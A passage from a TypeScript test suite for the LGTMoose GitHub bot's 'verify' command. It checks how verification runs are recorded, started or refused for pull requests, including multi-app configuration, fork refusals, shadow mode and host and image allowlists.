      "The repository's default branch couldn't be read, so nothing was run. Try again later.",
    ]);
    expect(f.logs.map((log) => log.message)).toContain(
      "verify: the repository's default branch is unknown",
    );
    expect(f.recorded).toEqual([]);
  });

  it("says runs can't be recorded when there's no store for them", async () => {
    const f = fake({ policy: POLICY });
    delete f.deps.store.recordVerifyRun;
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "This deployment can't record verify runs here, so nothing was run.",
    ]);
    expect(f.logs.map((log) => log.message)).toContain(
      "verify: there's no store to record the run in",
    );
  });

  it("answers `verify plan` with help, not a run", async () => {
    const f = fake({ policy: POLICY, body: "@lgtmoose verify plan" });
    await handleConversation(f.deps, job());
    expect(f.recorded).toEqual([]);
    expect(answer(f.replies)[0]).toContain("verify-plan");
    expect(f.read).not.toContain("tip@main");
  });

  it("logs every refusal instead of posting it in shadow mode", async () => {
    const f = fake({ policy: POLICY, shadow: true, pull: { headRepo: "someone/web" } });
    await handleConversation(f.deps, job());
    expect(f.replies).toEqual([]);
    expect(f.reactions).toEqual([]);
    const shadow = f.logs.find((log) => log.message === "shadow: command reply not posted");
    expect(String(shadow?.fields?.reply)).toContain("never run a pull request from a fork");
  });

  it("still records an accepted run in shadow mode, and only logs the reply", async () => {
    const f = fake({ policy: POLICY, shadow: true });
    await handleConversation(f.deps, job());
    expect(f.replies).toEqual([]);
    expect(f.recorded).toHaveLength(1);
    const shadow = f.logs.find((log) => log.message === "shadow: command reply not posted");
    expect(String(shadow?.fields?.reply)).toContain("Verify run recorded");
  });

  it("can't be read as an invalid ConfigError from elsewhere in the file", () => {
    // Only the verify: block is validated for a run: a bad key elsewhere doesn't refuse one.
    expect(parseVerifyRunsBlock(`gate: { nonsense: 1 }\n${BASE_YAML}`)).toMatchObject({
      environment: "staging",
    });
    expect(() => parseVerifyRunsBlock("verify: [1]")).toThrow(ConfigError);
  });
});

/** A base branch's block with `verify.apps` (NIC-1873): two apps, with their own settings. */
const APPS_YAML = `
verify:
  image: node24
  branches: [main]
  blocking: true
  apps:
    - name: web
      paths: ["apps/web/**", "packages/ui/**"]
      start: [pnpm --filter web dev]
      ready: { url: "http://localhost:3000/health" }
      environment: staging
      hosts: [api.staging.example.com]
    - name: api
      paths: ["apps/api/**"]
      image: python312
      setup: [pip install -r apps/api/requirements.txt]
      start: [python -m api]
      ready: { port: 8080 }
      timeout_minutes: 5
      environment: qa
      blocking: false
`;

/** What each app's run is recorded with, from APPS_YAML. */
const WEB_RUN = {
  app: "web",
  environment: "staging",
  blocking: true,
  setup: {
    image: "node24",
    start: { commands: ["pnpm --filter web dev"] },
    ready: { url: "http://localhost:3000/health" },
    readyTimeoutMinutes: 10,
    environment: "staging",
    hosts: ["api.staging.example.com"],
  },
};
const API_RUN = {
  app: "api",
  environment: "qa",
  blocking: false,
  setup: {
    image: "python312",
    setup: { commands: ["pip install -r apps/api/requirements.txt"] },
    start: { commands: ["python -m api"] },
    ready: { port: 8080 },
    readyTimeoutMinutes: 5,
    environment: "qa",
    hosts: [],
  },
};

describe("@lgtmoose verify with verify.apps (NIC-1873)", () => {
  it("records a run for each app the PR changes, every one before any starts", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      start: true,
      files: ["apps/api/main.py", "packages/ui/button.tsx", "README.md"],
    });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ ok: true, replied: true });
    // In the block's order, each with its own settings and the comment's request key.
    expect(f.recorded).toEqual([
      expect.objectContaining({ ...WEB_RUN, requestKey: "900", headSha: HEAD, status: "queued" }),
      expect.objectContaining({ ...API_RUN, requestKey: "900", headSha: HEAD, status: "queued" }),
    ]);
    expect(f.recorded[0]).toEqual({
      repo: REPO,
      prNumber: 12,
      headSha: HEAD,
      baseRef: "main",
      configSha: BASE_TIP,
      requestedBy: "maint",
      requestKey: "900",
      ...WEB_RUN,
      status: "queued",
    });
    const [web, api] = [f.ids.get("900#web"), f.ids.get("900#api")];
    expect(web).not.toBe(api);
    expect(f.events).toEqual(["record web", "record api", `start ${web}`, `start ${api}`]);
    expect(answer(f.replies)).toEqual([
      "Verify runs started for ccccccc: `web` with environment `staging`, `api` with environment `qa`. A comment here gives each result when its run ends.",
    ]);
  });

  it("matches a rename's path before, and records a blocked run per app without a runner", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      files: [{ path: "legacy/server.py", previousPath: "apps/api/server.py" }],
    });
    await handleConversation(f.deps, job());
    expect(f.recorded).toEqual([
      expect.objectContaining({
        ...API_RUN,
        status: "blocked",
        reason: VERIFY_RUNNER_NOT_DEPLOYED,
      }),
    ]);
    expect(answer(f.replies)).toEqual([
      `Verify run recorded for ccccccc: \`api\` with environment \`qa\`, but it's blocked: ${VERIFY_RUNNER_NOT_DEPLOYED}. Nothing was run.`,
    ]);
  });

  it("records nothing new on a redelivered comment, and starts each app's run again", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      start: true,
      files: ["apps/web/page.tsx", "apps/api/main.py"],
    });
    await handleConversation(f.deps, job());
    await handleConversation(f.deps, job());
    // Two apps, one store row each: the second delivery found both by request key and app.
    expect(f.ids.size).toBe(2);
    const [web, api] = [f.ids.get("900#web"), f.ids.get("900#api")];
    expect(f.started.map((run) => run.verifyRunId)).toEqual([web, api, web, api]);
  });

  it("runs only the app `verify <app>` names, whether or not the PR changes its files", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      start: true,
      body: "@lgtmoose verify web",
      files: ["apps/api/main.py"],
    });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ commands: ["verify_run"], ok: true });
    expect(f.recorded).toEqual([expect.objectContaining({ ...WEB_RUN, status: "queued" })]);
    expect(f.started).toHaveLength(1);
    expect(answer(f.replies)).toEqual([
      "Verify run started for ccccccc: `web` with environment `staging`. A comment here gives the result when it ends.",
    ]);
  });

  it("refuses an app the block doesn't list, naming the ones it does, and records nothing", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      start: true,
      body: "@lgtmoose verify docs",
    });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ ok: false, replied: true });
    expect(answer(f.replies)).toEqual([
      "`docs` isn't one of the apps in `verify.apps` on base branch main: they're `web`, `api`. Nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
    expect(f.started).toEqual([]);
  });

  it("refuses an app name on a single-app block, and records nothing", async () => {
    const f = fake({ policy: POLICY, start: true, body: "@lgtmoose verify web" });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "The `verify:` block on base branch main describes one app, not `verify.apps`, so `verify web` names no app. Comment `verify` alone to run it. Nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
  });

  it("replies and records nothing when the PR changes no app's paths", async () => {
    const f = fake({ policy: POLICY, baseYaml: APPS_YAML, start: true, files: ["docs/a.md"] });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ ok: false, replied: true });
    expect(answer(f.replies)).toEqual([
      "This pull request changes no file in the `paths` of any app in `verify.apps` on base branch main, so nothing was run. Comment `verify <app>` to run one of `web`, `api`.",
    ]);
    expect(f.recorded).toEqual([]);
    expect(f.started).toEqual([]);
  });

  it("asks for an app by name when GitHub's file list stops at its limit or can't be read", async () => {
    const many = Array.from({ length: PULL_FILES_LISTED_MAX }, (_, i) => `apps/web/f${i}.ts`);
    const cut = fake({ policy: POLICY, baseYaml: APPS_YAML, start: true, files: many });
    await handleConversation(cut.deps, job());
    expect(answer(cut.replies)[0]).toMatch(
      /^This pull request changes more than 3,000 files, more than GitHub lists, so LGTMoose can't tell which apps in `verify\.apps` it changes\. Nothing was run\. Comment `verify <app>` to run one of `web`, `api`\./,
    );
    expect(cut.recorded).toEqual([]);
    const unread = fake({ policy: POLICY, baseYaml: APPS_YAML, start: true });
    const github = await unread.deps.github(7);
    github.files = async () => {
      throw new Error("files: 502");
    };
    unread.deps.github = async () => github;
    await handleConversation(unread.deps, job());
    expect(answer(unread.replies)[0]).toContain(
      "The pull request's changed files couldn't be read, so LGTMoose can't tell which apps in `verify.apps` it changes. Nothing was run.",
    );
    expect(unread.recorded).toEqual([]);
    // `verify <app>` needs no file list.
    const named = fake({
      policy: POLICY,
      baseYaml: APPS_YAML,
      start: true,
      files: many,
      body: "@lgtmoose verify api",
    });
    await handleConversation(named.deps, job());
    expect(named.recorded).toEqual([expect.objectContaining(API_RUN)]);
  });

  it("refuses when an app to run has a host or an image the deployment doesn't approve", async () => {
    const hosts = fake({
      policy: { ...POLICY, hosts: [] },
      baseYaml: APPS_YAML,
      start: true,
      files: ["apps/api/main.py", "apps/web/page.tsx"],
    });
    await handleConversation(hosts.deps, job());
    expect(answer(hosts.replies)).toEqual([
      "`verify.hosts` for app `web` on base branch main lists hosts the deployment hasn't approved (`api.staging.example.com`), so nothing was run.",
    ]);
    // Neither app is recorded: every app is checked before any is.
    expect(hosts.recorded).toEqual([]);
    const image = fake({
      policy: { ...POLICY, images: ["node24"] },
      baseYaml: APPS_YAML,
      start: true,
      files: ["apps/api/main.py"],
    });
    await handleConversation(image.deps, job());
    expect(answer(image.replies)).toEqual([
      "`verify.image` for app `api` on base branch main names a base image the deployment doesn't list in `verify.images` (`python312`), so nothing was run.",
    ]);
    // An app the PR doesn't change isn't checked: web's host isn't approved, but web isn't run.
    const other = fake({
      policy: { ...POLICY, hosts: [] },
      baseYaml: APPS_YAML,
      start: true,
      files: ["apps/api/main.py"],
    });
    await handleConversation(other.deps, job());
    expect(other.recorded).toEqual([expect.objectContaining(API_RUN)]);
  });

  it("keeps the branch gate first", async () => {
    const g = fake({ policy: POLICY, baseYaml: APPS_YAML.replace("[main]", "[release]") });
    await handleConversation(g.deps, job());
    expect(answer(g.replies)[0]).toMatch(/isn't in `verify\.branches`/);
    expect(g.recorded).toEqual([]);
  });
});
